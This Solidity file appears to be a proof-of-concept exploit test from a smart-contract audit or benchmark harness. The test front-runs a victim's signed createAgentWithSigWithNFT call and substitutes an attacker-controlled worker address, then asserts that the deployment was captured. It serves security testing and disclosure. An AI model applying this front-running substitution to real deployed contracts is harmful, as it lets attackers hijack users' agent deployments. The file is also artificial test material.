// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L14b1_r2 is ExhibitHarness {
    function _setupNft(address signer, uint256 tokenId) private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(signer, tokenId);
    }

    function _signDeployment(bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        uint256 pk = 0xA11CE;
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        uint256 tokenId = 1;
        address signer = vm.addr(0xA11CE);
        _setupNft(signer, tokenId);

        bytes32 pid = keccak256("L02-project");
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";
        bytes memory sig = _signDeployment(pid, proposal, url);

        address attacker = address(0xA77AC);
        address attackerWorker = address(0xBAD);
        _attacker(attacker);
        _victim(signer);

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithSigWithNFT(bytes32,string,address,string,bytes,uint256)",
            pid,
            proposal,
            attackerWorker,
            url,
            sig,
            tokenId
        );

        vm.prank(attacker);
        bool ok = _bypass("substitutePrivateWorker", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        bytes32 reqId = blueprint.getLatestDeploymentRequestID(signer);
        (, address assignedWorker) = blueprint.requestDeploymentStatus(reqId);
        assertEq(assignedWorker, attackerWorker, "worker not captured");
        assertEq(blueprint.getWorkerPublicKey(attackerWorker).length, 0, "attacker worker has key");
    }
}
